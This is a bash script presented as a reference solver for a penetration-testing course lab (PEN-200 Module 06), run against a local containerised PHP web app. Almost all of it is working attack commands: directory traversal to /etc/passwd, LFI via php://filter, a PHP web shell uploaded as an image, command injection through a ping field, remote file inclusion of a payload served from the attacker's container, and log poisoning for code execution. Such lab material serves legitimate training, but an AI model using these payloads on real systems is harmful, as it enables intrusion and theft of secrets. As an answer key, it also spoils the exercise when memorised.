#!/usr/bin/env bash
# PEN-200 Module 06 - reference solver for the non-interactive flags.
# Run INSIDE the Kali container, against the LOCAL lab target only:
#   docker exec -it pen200-m06-kali bash
#   apt-get update && apt-get install -y curl python3
#   bash solve.sh            # (copy this file in, or paste it)
#
# It demonstrates traversal, LFI (php://filter), command injection, upload, RFI
# and LFI->RCE via log poisoning. The interactive reverse shell (Ex. 6) and the
# DVWA Medium step are manual - see README.md. LAB TARGET ONLY; never aim this
# at anything you do not own.
set -u
T='http://pen200-m06-webapp'

echo "== Ex1: directory traversal =="
curl -s "$T/download.php?file=../../../../etc/passwd" | head -n 2
curl -s "$T/download.php?file=../../../../opt/secrets/traversal.flag"

echo "== Ex2: LFI source disclosure via php://filter =="
curl -s "$T/include.php?file=php://filter/convert.base64-encode/resource=config.php" \
  | grep -oE '[A-Za-z0-9+/=]{40,}' | base64 -d | grep -i flag

echo "== Ex3: file upload web shell =="
echo '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php
curl -s -F 'avatar=@/tmp/shell.php;type=image/jpeg' "$T/upload.php"
curl -s --get --data-urlencode 'cmd=cat /opt/secrets/upload.flag' "$T/uploads/shell.php"

echo "== Ex4: command injection =="
curl -s --get --data-urlencode 'host=127.0.0.1; cat /opt/secrets/cmdi.flag' "$T/ping.php" | tail -n 1

echo "== Ex5: RFI from a payload we host on Kali =="
echo '<?php system($_GET["c"]); ?>' > /tmp/evil.php
( cd /tmp && python3 -m http.server 8000 >/dev/null 2>&1 & echo $! > /tmp/http.pid )
sleep 1
curl -s --get \
  --data-urlencode 'file=http://pen200-m06-kali:8000/evil.php' \
  --data-urlencode 'c=cat /opt/secrets/rfi.flag' \
  "$T/include.php"
kill "$(cat /tmp/http.pid)" 2>/dev/null || true

echo "== Ex6: LFI -> RCE via access-log poisoning (proof, not a flag) =="
curl -s "$T/" -A '<?php system($_GET["c"]); ?>' >/dev/null
curl -s "$T/include.php?file=/var/log/apache2/access.log&c=id" | grep -o 'uid=[^ ]*' | tail -n 1

echo "[+] Done. Reverse shell (Ex.6) and DVWA Medium are manual - see README.md."
